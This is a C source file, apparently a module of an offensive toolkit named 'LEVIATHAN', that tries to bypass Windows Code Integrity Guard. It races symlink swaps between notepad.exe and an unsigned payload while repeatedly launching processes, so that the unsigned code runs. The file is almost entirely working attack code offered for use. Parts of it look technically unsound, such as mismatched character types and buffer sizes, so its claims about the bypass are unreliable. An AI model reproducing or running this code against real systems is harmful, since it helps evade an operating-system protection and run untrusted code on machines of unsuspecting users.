/*
 * LEVIATHAN — WINDOWS CODE INTEGRITY GUARD BYPASS
 *
 * Bypasses Windows Code Integrity Guard (CIG) by racing the
 * module validation check in NtCreateUserProcess against
 * a DLL redirect. When CIG validates the binary path, it
 * points to a legitimate signed binary. Between validation
 * and actual load, the path is swapped to an unsigned payload.
 *
 * Math:
 *   CIG check: NtCreateUserProcess → CiValidateImagePath(path)
 *   Race: between CiValidateImagePath and actual file mapping
 *   Attack: symlink to signed.exe → CIG passes → swap → maps payload
 */

#include "../include/advanced.h"

static volatile LONG g_cig_stop = 0;

static DWORD WINAPI cig_symlink_flipper(LPVOID param) {
    const char *symlink_path = (const char *)param;
    const char *signed_binary = "C:\\Windows\\System32\\notepad.exe";
    const char *payload = "C:\\Windows\\Temp\\lv_payload.exe";

    while (!g_cig_stop) {
        /* Create symlink pointing to signed binary */
        CreateSymbolicLinkA(symlink_path, signed_binary, 0);
        /* Tight spin */
        for (volatile int i = 0; i < 5; i++);
        /* Swap to point to payload */
        DeleteFileA(symlink_path);
        CreateSymbolicLinkA(symlink_path, payload, 0);
        for (volatile int i = 0; i < 5; i++);
        DeleteFileA(symlink_path);
    }
    return 0;
}

void ad_win_cig_bypass(void) {
    char symlink_path[MAX_PATH];
    GetTempPathA(MAX_PATH, symlink_path);
    strcat(symlink_path, "lv_cig_link.exe");

    /* Need SeCreateSymbolicLinkPrivilege (admin or developer mode) */
    HANDLE hToken;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES, &hToken))
        return;

    LUID luid;
    if (LookupPrivilegeValueA(NULL, SE_CREATE_SYMBOLIC_LINK_NAME, &luid)) {
        TOKEN_PRIVILEGES tp = {
            .PrivilegeCount = 1,
            .Privileges[0] = { luid, SE_PRIVILEGE_ENABLED }
        };
        AdjustTokenPrivileges(hToken, FALSE, &tp, sizeof(tp), NULL, NULL);
    }
    CloseHandle(hToken);

    /* Launch the symlink flipper */
    HANDLE hFlipper = CreateThread(NULL, 0, cig_symlink_flipper,
                                   symlink_path, 0, NULL);

    g_cig_stop = 0;

    /* Race: spawn a CIG-protected process via the symlink */
    for (int i = 0; i < 50000 && !g_cig_stop; i++) {
        STARTUPINFOA si = { .cb = sizeof(si) };
        PROCESS_INFORMATION pi = {0};

        if (CreateProcessA(symlink_path, NULL, NULL, NULL, FALSE,
                           CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
            /* If it loaded our payload instead of notepad, we won the race */
            WaitForSingleObject(pi.hProcess, 100);

            /* Check if the process is actually notepad (CIG held)
             * or our payload (CIG bypassed) */
            TCHAR procName[MAX_PATH] = {0};
            DWORD nameLen = sizeof(procName);
            HANDLE hProc = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE,
                                       pi.dwProcessId);
            if (hProc) {
                if (QueryFullProcessImageNameA(hProc, 0, procName, &nameLen)) {
                    if (strstr(procName, "lv_payload")) {
                        /* CIG bypassed! */
                        g_cig_stop = 1;
                    }
                }
                CloseHandle(hProc);
            }

            CloseHandle(pi.hProcess);
            CloseHandle(pi.hThread);
        }
    }

    g_cig_stop = 1;
    if (hFlipper) {
        WaitForSingleObject(hFlipper, 1000);
        CloseHandle(hFlipper);
    }

    DeleteFileA(symlink_path);
    g_state.mod_count++;
}
